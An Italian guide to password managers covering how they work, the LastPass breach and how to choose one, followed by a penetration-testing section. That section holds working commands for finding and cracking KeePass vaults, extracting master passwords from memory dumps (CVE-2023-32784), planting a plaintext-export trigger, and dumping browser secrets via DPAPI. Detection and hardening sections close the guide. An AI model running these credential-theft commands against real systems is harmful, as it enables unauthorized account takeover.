---
title: "Password Manager: Cos'è, Come Sceglierlo e Se È Sicuro"
slug: password-manager
description: "Password manager: cos'è, come funziona, se è sicuro e come sceglierlo. Poi gli attacchi veri, da KeePass a Google Chrome, e i passi per iniziare oggi."
image: /password-manager.webp
draft: false
date: 2027-01-01T12:00:00.000Z
lastmod: 2027-01-01T12:00:00.000Z
categories:
  - guides-resources
subcategories:
  - concetti
tags: []
---
Un **password manager** (gestore di password) è un programma che conserva tutte le tue password in un archivio cifrato, ne crea di nuove e le inserisce nei siti al posto tuo. Tu ricordi una sola password, quella principale, e ogni account ne ha una lunga e diversa. È sicuro per quasi tutti, ed è molto meglio che riusare la stessa password. Ha però un punto debole chiaro: chi ottiene l'archivio aperto ottiene tutto. Qui trovi come funziona, come sceglierlo e dove si trova quello di Google. Poi la parte che di solito manca: come viene attaccato in un penetration test (un attacco simulato e autorizzato) e che cosa cambia per te.

## Cos'è un password manager e come funziona

Pensa a una cassaforte con dentro un foglio per ogni sito: indirizzo, nome utente, password. La cassaforte si chiama *vault* (archivio) ed è un file cifrato. Si apre solo con la **password principale**, detta anche *master password*.

La password principale non viene usata così com'è. Una funzione lenta di proposito, chiamata KDF (derivazione della chiave), la trasforma nella chiave che apre l'archivio. Per te l'attesa è di un attimo. Per chi prova milioni di password, quell'attimo si ripete a ogni tentativo.

![Che cosa succede quando entri in un sito](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDU4MyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtUdSB8IFBhc3N3b3JkIG1hbmFnZXIgfCBTaXRvJnF1b3Q7LCAmcXVvdDsxICZndDsgMiB8IFBhc3N3b3JkIHByaW5jaXBhbGUgbyBpbXByb250YSZxdW90OywgJnF1b3Q7MiAmZ3Q7IDEgfCBBcmNoaXZpbyBhcGVydG8gc3VsIHR1byBkaXNwb3NpdGl2byZxdW90OywgJnF1b3Q7MSAmZ3Q7IDMgfCBBcHJpIGxhIHBhZ2luYSBkaSBhY2Nlc3NvJnF1b3Q7LCAmcXVvdDsyICZndDsgMyB8IEluZGlyaXp6byB1Z3VhbGU6IGluc2VyaXNjZSBsYSBwYXNzd29yZCZxdW90OywgJnF1b3Q7ISAzICZndDsgMiB8IEluZGlyaXp6byBkaXZlcnNvOiBuZXNzdW5hIHByb3Bvc3RhJnF1b3Q7XV0iPgogIDxkZWZzPgogICAgPG1hcmtlciBpZD0iYXJyb3ciIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZmZmZmYiLz4KICAgIDwvbWFya2VyPgogICAgPG1hcmtlciBpZD0iYXJyb3dSZWQiIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZjAxMDMiLz4KICAgIDwvbWFya2VyPgogIDwvZGVmcz4KICA8cmVjdCB3aWR0aD0iNTYwIiBoZWlnaHQ9IjU4MyIgZmlsbD0iIzZiMDAwMSIvPgogIDxsaW5lIHgxPSIxMDEuMzMzIiB5MT0iMTAwIiB4Mj0iMTAxLjMzMyIgeTI9IjU3MSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxsaW5lIHgxPSIyODAiIHkxPSIxMDAiIHgyPSIyODAiIHkyPSI1NzEiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8bGluZSB4MT0iNDU4LjY2NyIgeTE9IjEwMCIgeDI9IjQ1OC42NjciIHkyPSI1NzEiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8cmVjdCB4PSI2Mi4zMzYzIiB5PSIxMTQiIHdpZHRoPSIyNTYuNjYxIiBoZWlnaHQ9IjU4IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjE5MC42NjciIHk9IjEzNiIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+MS4gUGFzc3dvcmQgcHJpbmNpcGFsZSBvPC90ZXh0PgogIDx0ZXh0IHg9IjE5MC42NjciIHk9IjE1OSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+aW1wcm9udGE8L3RleHQ+CiAgPGxpbmUgeDE9IjEwMS4zMzMiIHkxPSIxODYiIHgyPSIyNzYiIHkyPSIxODYiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjYxLjk1MTEiIHk9IjIxMCIgd2lkdGg9IjI1Ny40MzEiIGhlaWdodD0iNTgiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMTkwLjY2NyIgeT0iMjMyIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4yLiBBcmNoaXZpbyBhcGVydG8gc3VsIHR1bzwvdGV4dD4KICA8dGV4dCB4PSIxOTAuNjY3IiB5PSIyNTUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPmRpc3Bvc2l0aXZvPC90ZXh0PgogIDxsaW5lIHgxPSIyODAiIHkxPSIyODIiIHgyPSIxMDUuMzMzIiB5Mj0iMjgyIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIxNDAuNDk5IiB5PSIzMDYiIHdpZHRoPSIyNzkuMDAyIiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMzI4IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4zLiBBcHJpIGxhIHBhZ2luYSBkaSBhY2Nlc3NvPC90ZXh0PgogIDxsaW5lIHgxPSIxMDEuMzMzIiB5MT0iMzU1IiB4Mj0iNDU0LjY2NyIgeTI9IjM1NSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMjExLjkyIiB5PSIzNzkiIHdpZHRoPSIzMTQuODI2IiBoZWlnaHQ9IjU4IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjM2OS4zMzMiIHk9IjQwMSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+NC4gSW5kaXJpenpvIHVndWFsZTogaW5zZXJpc2NlIGxhPC90ZXh0PgogIDx0ZXh0IHg9IjM2OS4zMzMiIHk9IjQyNCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+cGFzc3dvcmQ8L3RleHQ+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjQ1MSIgeDI9IjQ1NC42NjciIHkyPSI0NTEiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjIyMy40NzYiIHk9IjQ3NSIgd2lkdGg9IjI5MS43MTQiIGhlaWdodD0iNTgiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMzY5LjMzMyIgeT0iNDk3IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj41LiBJbmRpcml6em8gZGl2ZXJzbzogbmVzc3VuYTwvdGV4dD4KICA8dGV4dCB4PSIzNjkuMzMzIiB5PSI1MjAiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZjAxMDMiPnByb3Bvc3RhPC90ZXh0PgogIDxsaW5lIHgxPSI0NTguNjY3IiB5MT0iNTQ3IiB4Mj0iMjg0IiB5Mj0iNTQ3IiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvd1JlZCkiLz4KICA8cmVjdCB4PSIyMCIgeT0iMjQiIHdpZHRoPSIxNjIuNjY3IiBoZWlnaHQ9Ijc2IiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIxMDEuMzMzIiB5PSI2OSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+VHU8L3RleHQ+CiAgPHJlY3QgeD0iMTk4LjY2NyIgeT0iMjQiIHdpZHRoPSIxNjIuNjY3IiBoZWlnaHQ9Ijc2IiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPlBhc3N3b3JkPC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iODEuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+bWFuYWdlcjwvdGV4dD4KICA8cmVjdCB4PSIzNzcuMzMzIiB5PSIyNCIgd2lkdGg9IjE2Mi42NjciIGhlaWdodD0iNzYiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjQ1OC42NjciIHk9IjY5IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj5TaXRvPC90ZXh0Pgo8L3N2Zz4K)

L'ultimo passaggio vale quanto la cifratura. Il programma confronta l'indirizzo vero della pagina con quello salvato. Se sei finito su una copia fatta bene, tu puoi cascarci, lui di solito non propone niente. Quel silenzio è un avviso: non copiare la password a mano.

Oltre alle password può conservare passkey (chiavi di accesso che sostituiscono la password), carte, note e codici di verifica.

## Un password manager è sicuro?

Sì, per la maggior parte delle persone. Il centro britannico per la sicurezza informatica, NCSC, li consiglia e ammette anche i difetti: sono un bersaglio attraente, in passato sono stati attaccati con successo e succederà ancora.

Il confronto giusto non è con la perfezione, è con quello che fai oggi:

| Situazione | Senza password manager | Con password manager |
| --- | --- | --- |
| Un sito dove sei iscritto viene violato | Se hai riusato la password, provano la stessa coppia ovunque | Cambi una password sola |
| Arrivi su una pagina di accesso falsa | Decidi tu a occhio | Non propone la password, perché l'indirizzo è diverso |
| Un malware gira sul tuo computer | Ruba quello che digiti e quello che salva il browser | Può rubare tutto quando l'archivio è aperto |
| Dimentichi la password | La reimposti sito per sito | Se è quella principale, rischi di perdere l'archivio |

La prima riga è il motivo per usarlo. Provare su altri siti le password rubate si chiama [credential stuffing](/articoli/credential-stuffing/) ed è tra gli attacchi più economici che esistano. Per sapere se le tue sono già in giro c'è [Have I Been Pwned](/articoli/have-i-been-pwned/).

La terza riga è il limite vero. Nessun password manager ti salva su un computer già infetto.

### Il furto degli archivi di LastPass nel 2022

È il caso da conoscere prima di scegliere. Il 25 agosto 2022 LastPass comunicò un'intrusione nell'ambiente di sviluppo. Il 30 novembre ne comunicò una seconda, molto più grave: i ladri avevano preso copie cifrate degli archivi di alcuni clienti e altri dati personali.

Un archivio cifrato rubato non si apre da solo, però si può attaccare **senza limiti di tentativi e senza che nessuno se ne accorga**. Secondo i ricercatori citati da KrebsOnSecurity, molte vittime dei furti di criptovalute successivi avevano tre cose in comune:

- una password principale debole;
- un account vecchio, protetto con meno iterazioni (i giri della funzione lenta);
- la frase di recupero del portafoglio salvata nelle note.

Nel marzo 2025 gli investigatori federali americani hanno scritto in un atto di essere arrivati alla stessa conclusione, per un furto da 150 milioni di dollari. LastPass ha risposto di non avere prove definitive del legame.

La lezione vale per qualsiasi prodotto: l'archivio può uscire, quindi **la password principale deve reggere da sola**.

### Se dimentico la password principale?

Dipende dal prodotto. Dove solo tu hai la chiave, l'assistenza non può riaprirti l'archivio. Prima di riempirlo cerca la voce «recupero» e prepara quello che offre: codice di recupero, contatto di emergenza, foglio stampato. Tienilo in un posto chiuso a chiave, lontano dal computer.

## Password manager by Google: cos'è e dove si trova

È il **Gestore delle password di Google**, già dentro Chrome e Android. Non devi installare niente: se Chrome ti ha chiesto «Vuoi salvare la password?» e hai detto sì, lo stai già usando.

| Dove sei | Come lo apri |
| --- | --- |
| Da qualsiasi browser | Vai su `passwords.google.com` e accedi al tuo account |
| Chrome sul computer | Scrivi `chrome://password-manager/settings` nella barra degli indirizzi |
| Chrome sul computer, dai menu | Altro, poi **Password e compilazione automatica**, poi **Gestore delle password di Google** |
| Android | Impostazioni, Google, poi la voce del gestore delle password. Il percorso cambia con la marca |

Da lì vedi le password salvate, le modifichi, le esporti e lanci il **Controllo password**, che segnala quelle finite in una violazione.

### Il password manager di Google è sicuro?

Le password sono cifrate in viaggio e sui server. Nella modalità normale, però, la chiave sta nel tuo account Google: è Google a usarla quando ti servono le password. Chi entra nel tuo account può arrivare a tutto.

Due impostazioni fanno la differenza:

1. **Verifica in due passaggi** sull'account Google, meglio con una passkey o una chiave fisica.
2. **Crittografia on-device** (sul dispositivo), nelle impostazioni del gestore. La chiave la tieni tu e Google non può leggere le password. Attenzione: una volta attivata [non si può togliere](https://support.google.com/accounts/answer/11350823?hl=it) e, se perdi la chiave, puoi perdere anche le password.

### A cosa serve il PIN del Gestore delle password di Google

Chrome lo fa creare quando salvi la prima passkey su un computer o su un iPhone. Serve a usare le passkey su un dispositivo nuovo e a dimostrare che sei tu. Non è il PIN della SIM e non è la password di Google.

Se lo hai dimenticato, apri Chrome su un dispositivo dove hai già usato il gestore, entra nelle sue impostazioni e scegli **Cambia il PIN del Gestore delle password di Google**. Nessuno può dirti quello vecchio. Se non recuperi il PIN da nessun dispositivo resta solo la cancellazione delle passkey, da ricreare poi sito per sito.

## Password manager su iPhone, Android e Windows

Ogni sistema ne ha già uno. Per cominciare bastano, purché il telefono abbia un blocco schermo serio.

- **iPhone, iPad e Mac**: da iOS 18 e macOS Sequoia c'è l'app **Password**. Tiene password, passkey, Wi-Fi e codici di verifica e li passa da un dispositivo all'altro con il portachiavi iCloud. Su un PC la raggiungi con iCloud per Windows.
- **Android**: c'è il gestore di Google. Sui telefoni Galaxy trovi anche **Samsung Pass**, che sblocca con i dati biometrici.
- **Windows**: Microsoft Password Manager sta dentro Edge e usa il tuo account Microsoft.

Se hai un iPhone e un PC Windows, oppure usi browser diversi, conviene un programma separato che funzioni ovunque.

## Come scegliere il miglior password manager per te

Non pubblichiamo una classifica: non abbiamo provato tutti i prodotti e una lista di «migliori» senza prove sarebbe pubblicità. Ci sono però tre famiglie, e quella giusta si riconosce in fretta.

| Tipo | Esempi | Va bene se | Punto debole |
| --- | --- | --- | --- |
| Nel browser o nel sistema | Google, Apple, Microsoft | Vuoi partire subito e resti in un solo ecosistema | Tutto dipende da quell'account |
| Separato, con archivio online | Bitwarden, 1Password, Proton Pass, Keeper, NordPass | Usi dispositivi diversi o condividi con famiglia e colleghi | L'archivio sta sui server di un'azienda, che può essere violata |
| File sul tuo dispositivo | KeePassXC, KeePass | Vuoi il controllo completo | Copie e sincronizzazione le fai tu |

Poi fai queste domande al sito del produttore. Se una risposta non si trova, è già un'informazione:

1. La cifratura avviene sul mio dispositivo e l'azienda **non può** leggere l'archivio?
2. Anche gli indirizzi dei siti e le note sono cifrati, o solo le password?
3. Quale KDF usa e con quali valori? **Argon2id** oppure PBKDF2 con centinaia di migliaia di iterazioni sono buone risposte. Gli account vecchi vengono aggiornati?
4. Ha la verifica in due passaggi con passkey o chiave fisica?
5. Ci sono verifiche di sicurezza esterne pubblicate per intero?
6. Posso esportare tutto e andarmene?
7. Come ha raccontato l'ultimo incidente? Date e dettagli valgono più del logo «sicuro».

Le stesse domande valgono per Norton, Kaspersky, Avira e Bitdefender. Il fatto che sia compreso nell'antivirus è comodo, non è una prova di sicurezza.

### Password manager gratuito: quali sono

Gratis non vuol dire peggiore. **KeePassXC** e **KeePass** sono gratuiti e con codice aperto. I gestori di Google, Apple e Microsoft non chiedono un abbonamento. Diversi servizi online, tra cui **Bitwarden**, hanno un piano gratuito: controlla sul sito se limita il numero di dispositivi.

Scarica sempre dal sito del produttore o dallo store ufficiale, scrivendo l'indirizzo. Un falso password manager è il modo più semplice per farsi consegnare tutte le password in una volta.

## Come si attacca un password manager in un penetration test

Quasi mai si rompe la cifratura. Si cerca un archivio dimenticato, una password principale debole o un programma già aperto. Tutto quello che segue si fa solo su sistemi tuoi o con un'autorizzazione scritta.

| Che cosa ho in mano | Strada | Che cosa ottengo |
| --- | --- | --- |
| Solo il file `.kdbx` | keepass2john, poi John o Hashcat | La password principale, se è debole |
| Un dump di memoria con KeePass vecchio | CVE-2023-32784 | La password principale, tranne il primo carattere |
| Scrittura sul profilo dell'utente | Trigger di KeePass prima della 2.54 | Esportazione in chiaro alla prossima apertura |
| Una sessione dell'utente su Windows | Browser e DPAPI | Password e cookie salvati nel browser |
| Solo l'indirizzo email | Phishing | Password principale e sessione |

Nel catalogo MITRE ATT&CK è la tecnica **T1555.005**, quella dei browser è T1555.003.

### Trovare gli archivi KeePass

KeePass è il caso tipico nelle aziende, perché l'archivio è un file normale: finisce in cartelle condivise, backup e allegati.

```bash
# Linux o una condivisione montata: archivi e file chiave
find /mnt/share -type f \( -iname '*.kdbx' -o -iname '*.kdb' -o -iname '*.keyx' -o -iname '*.key' \) 2>/dev/null
```

```powershell
# Windows: archivi, file chiave e configurazione nelle cartelle degli utenti
Get-ChildItem C:\Users -Recurse -Force -Include *.kdbx,*.kdb,*.keyx,KeePass.config.xml -ErrorAction SilentlyContinue |
  Select-Object FullName, LastWriteTime
```

Guarda soprattutto `KeePass.config.xml`, in `AppData\Roaming\KeePass`: ricorda gli ultimi archivi aperti e il file chiave associato. Ti dice dove cercare anche quando l'archivio sta su un server.

Con un account amministratore sulla macchina, NetExec fa la stessa ricerca a distanza:

```bash
# Cerca il processo KeePass.exe e i file collegati
nxc smb "$TARGET" -u "$USER" -p "$PASS" -M keepass_discover
```

Una data di modifica recente vuol dire archivio in uso. Uno fermo da anni può contenere password mai cambiate, quindi va controllato lo stesso.

### Craccare un file KeePass con keepass2john e Hashcat

L'archivio contiene quello che serve per verificare una password. `keepass2john`, compreso nella versione Jumbo di [John the Ripper](/articoli/john-the-ripper/), lo estrae in una riga:

```bash
# Dall'archivio alla riga da craccare
keepass2john Vault.kdbx > vault.hash
# Se hai trovato anche il file chiave, aggiungilo
keepass2john -k secret.keyx Vault.kdbx > vault.hash
# Primo tentativo con una lista di parole
john --format=KeePass --wordlist=words.txt vault.hash
# Mostra il risultato
john --show vault.hash
```

Abbiamo creato un archivio di prova con KeePassXC e la password `autumn2024`. John l'ha trovata subito:

```text
Loaded 1 password hash (KeePass [AES/Argon2 512/512 AVX512F])
Cost 1 (t (rounds)) is 1000000 for all loaded hashes
Cost 4 (KDF [0=Argon2d 2=Argon2id 3=AES]) is 3 for all loaded hashes
autumn2024       (Vault)
```

La riga che conta è `Cost 4`. Ti dice quale KDF protegge l'archivio, e da lì dipende lo strumento:

| Inizio della riga | Formato | Hashcat |
| --- | --- | --- |
| `$keepass$*2*` | KDBX 3, KDF basata su AES | Tipo 13400 |
| `$keepass$*4*` con Argon2 | KDBX 4 | Tipo 34300, nelle versioni recenti |
| `$keepass$*4*` con AES | KDBX 4 | Tipo 34301, nelle versioni recenti |

```bash
# KDBX 3 con una lista; --username salta il nome messo da keepass2john
hashcat -m 13400 --username vault.hash words.txt
# Parola più anno: prova autumn2020, autumn2021 e così via
hashcat -m 13400 --username vault.hash -a 6 base.txt '202?d'
```

Il secondo comando ha trovato `autumn2024` partendo da un file con due sole parole. Una stagione più un anno non è una password principale, anche se ha dieci caratteri. Liste, regole e maschere sono spiegate nella [guida a Hashcat](/articoli/hashcat/).

Che cosa può andare storto:

- **`Salt-value exception` in Hashcat**: la 6.2.6 risponde così a un archivio KDBX 4 con Argon2. Serve una versione più recente oppure John, che nella nostra prova lo ha aperto.
- **Nessun risultato anche con la password giusta**: l'archivio usa un file chiave. Senza `-k` la nostra prova è fallita, con il file chiave è riuscita.
- **`john` non conosce il formato KeePass**: hai la versione base della distribuzione, serve la Jumbo.

### Leggere la password principale dalla memoria con CVE-2023-32784

KeePass 2 fino alla 2.53.1 lasciava in memoria un pezzo di testo per ogni carattere digitato nella casella della password. Chi ha un dump (la copia della memoria) ricostruisce la password principale, tranne il primo carattere. Funziona anche con l'archivio bloccato e, a volte, dopo la chiusura del programma. Vanno bene il dump del processo, `pagefile.sys`, `hiberfil.sys` o la RAM intera.

```powershell
# Serve .NET; il dump del processo si crea anche da Gestione attività
git clone https://github.com/vdohney/keepass-password-dumper
cd keepass-password-dumper
dotnet run C:\Lab\KeePass.DMP
```

Nel risultato guarda i caratteri proposti per ogni posizione: se sono più di uno, l'utente ha digitato più password. Il primo carattere si prova a mano. Non funziona se la password è stata incollata, e KeePassXC non è coinvolto perché è un programma diverso. Il difetto è corretto dalla versione 2.54. Per ottenere e leggere un'immagine della RAM c'è la [guida a Volatility 3](/articoli/volatility-3-guida-memory-forensics/).

### Abusare dei trigger di KeePass

I *trigger* sono automatismi: «quando apro l'archivio, fai questo». Prima della 2.54 stavano nella configurazione dell'utente. Chi poteva scrivere quel file aggiungeva un trigger che esporta tutto in chiaro alla prossima apertura, senza conoscere la password. È il caso CVE-2023-24055, che il produttore contesta: per lui, chi può già scrivere in quel profilo ha vinto comunque.

```bash
# Il percorso arriva da keepass_discover; CHECK dice se c'è già un trigger malevolo
nxc smb "$TARGET" -u "$USER" -p "$PASS" -M keepass_trigger -o ACTION=CHECK KEEPASS_CONFIG_PATH="$CONFIG"
# Inserisce il trigger di esportazione, solo se è previsto dall'incarico
nxc smb "$TARGET" -u "$USER" -p "$PASS" -M keepass_trigger -o ACTION=ADD KEEPASS_CONFIG_PATH="$CONFIG"
# Toglie il trigger e cancella il file esportato
nxc smb "$TARGET" -u "$USER" -p "$PASS" -M keepass_trigger -o ACTION=CLEAN KEEPASS_CONFIG_PATH="$CONFIG"
```

L'esportazione è un file `export.xml` con tutte le password dell'azienda in chiaro, di norma in `C:\Users\Public`. Non lasciarlo lì nemmeno un minuto: concorda prima dove metterlo e chiudi sempre con `CLEAN`.

Dalla 2.54 i trigger valgono solo se stanno nel file di configurazione imposto dall'amministratore. Se l'utente non può scrivere nella cartella del programma, questa strada è chiusa.

### Password salvate nel browser e DPAPI

Su Windows i browser basati su Chromium proteggono le password con [DPAPI](/articoli/dpapi/), il servizio di Windows che cifra i segreti con la chiave dell'utente. Il limite è scritto nella sua logica: un programma avviato **da quell'utente** può chiedere a Windows di decifrarli.

```bash
# Segreti protetti da DPAPI su una macchina remota, browser compresi
nxc smb "$TARGET" -u "$USER" -p "$PASS" --dpapi
```

Servono i diritti di amministratore locale. Nel risultato cerca prima gli accessi a VPN, posta e pannelli di amministrazione. Dalla sessione dell'utente lo stesso lavoro si fa con [SharpDPAPI](/articoli/sharpdpapi/) e il suo SharpChrome.

Da Chrome 127 c'è una protezione in più, **App-Bound Encryption**: un servizio con privilegi di sistema controlla quale programma chiede il dato. È partita dai cookie. Non rende impossibile il furto, però costringe il malware a ottenere privilegi alti o a iniettarsi in Chrome, cioè a farsi notare.

### Infostealer: il furto più comune

Un *infostealer* è un malware che in pochi secondi raccoglie password del browser, cookie, portafogli e file interessanti, e li spedisce a chi lo controlla. Arriva con programmi craccati, falsi aggiornamenti e pagine che ti chiedono di incollare un comando.

Con un password manager separato e **bloccato** trova un archivio cifrato. Con l'archivio aperto, o con un [keylogger](/articoli/keylogger/) che registra la password principale, la protezione salta. Per questo il blocco automatico conta quanto la cifratura. E i cookie rubati aprono gli account senza chiedere niente. Dopo un'infezione vanno chiuse anche le sessioni.

### Phishing della password principale

Una pagina copia l'accesso del servizio e chiede password principale e codice. L'esca è quasi sempre un allarme: «archivio violato, verifica subito». Con un proxy come [Evilginx](/articoli/evilginx3-aitm-mfa-bypass/) l'attaccante passa i dati al sito vero e si tiene la sessione, anche se c'è il codice a sei cifre.

In un test autorizzato si misura quante persone segnalano il messaggio, e le password inserite non si conservano. Per difendersi la regola è una: la password principale si scrive solo nell'app o nell'estensione, mai in una pagina aperta da un link. Passkey e chiavi fisiche fermano questo attacco, perché sono legate all'indirizzo vero. Gli altri schemi sono nella guida al [phishing](/articoli/phishing/).

### Clickjacking delle estensioni

Nel 2025 il ricercatore Marek Tóth ha mostrato che una pagina malevola può rendere invisibile il riquadro che l'estensione inserisce nel sito. Tu credi di chiudere un avviso sui cookie e invece confermi il riempimento dei dati. Il bollettino VU#516608 del CERT/CC conferma il problema per più prodotti: consiglia di aggiornare browser ed estensione e, se serve, di limitare il riempimento automatico.

La base dell'attacco è la stessa del [clickjacking](/articoli/clickjacking/) tradizionale. Qui però il riquadro fa parte della pagina, quindi le difese contro gli iframe non bastano.

## Come rilevare un attacco a un password manager

Il segnale utile è quasi sempre lo stesso: un programma che non c'entra tocca l'archivio, la configurazione o il processo.

| Che cosa cercare | Dove | Perché |
| --- | --- | --- |
| Un processo che apre `KeePass.exe` per leggerne la memoria | Sysmon, evento 10 | Dump o estrazione della chiave |
| Creazione di `.kdbx`, `.dmp` o `export.xml` in cartelle insolite | Sysmon, evento 11 | Copia dell'archivio o esportazione |
| Ricerche di `*.kdbx` dalla riga di comando | Sysmon, evento 1 | Caccia agli archivi |
| Decifratura fallita in Chrome | Registro Applicazione, origine Chrome, evento 257 | Un altro programma prova a leggere i dati |
| Accesso all'archivio online da un dispositivo nuovo | Registro del servizio | Password principale o sessione rubata |

```powershell
# Trigger rimasti nelle configurazioni degli utenti
Get-ChildItem C:\Users\*\AppData\Roaming\KeePass\KeePass.config.xml -ErrorAction SilentlyContinue |
  Select-String -Pattern '<Trigger>'
# Verifiche fallite della protezione di Chrome
Get-WinEvent -FilterHashtable @{LogName='Application'; ProviderName='Chrome'; Id=257} -ErrorAction SilentlyContinue
```

Il primo comando dovrebbe restare vuoto. Se trova una riga, controlla che quel trigger lo abbia creato l'utente. L'evento 257 può nascere anche da un profilo spostato su un altro computer: è un indizio, non una condanna.

Una trappola semplice: metti in una condivisione un file `.kdbx` finto, con un nome credibile, e attiva un avviso su chi lo legge. Nessuno ha motivo di aprirlo.

## Come difendere l'archivio delle password

Per te, in ordine di importanza:

1. **Password principale lunga e solo sua.** Sei parole estratte a caso da un programma, non una frase famosa.
2. **Verifica in due passaggi** sull'account del gestore e sull'email che lo recupera.
3. **Blocco automatico** dopo pochi minuti e quando chiudi il portatile.
4. **Aggiornamenti** di programma, estensione e browser.
5. **Niente frasi di recupero** dei portafogli di criptovalute nell'archivio.
6. **Una copia di riserva** dell'archivio, cifrata, su un supporto staccato.

Per un'azienda si aggiungono KeePass 2.54 o successivo ovunque, un elenco di estensioni permesse nel browser, utenti senza diritti di amministratore e una ricerca periodica di `.kdbx` nelle condivisioni. I trigger si possono spegnere per tutti con il [file di configurazione imposto](https://keepass.info/help/kb/config_enf.html), `KeePass.config.enforced.xml`, nella cartella del programma:

```xml
<?xml version="1.0" encoding="utf-8"?>
<Configuration xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema">
  <Application>
    <TriggerSystem>
      <Enabled>false</Enabled>
    </TriggerSystem>
  </Application>
</Configuration>
```

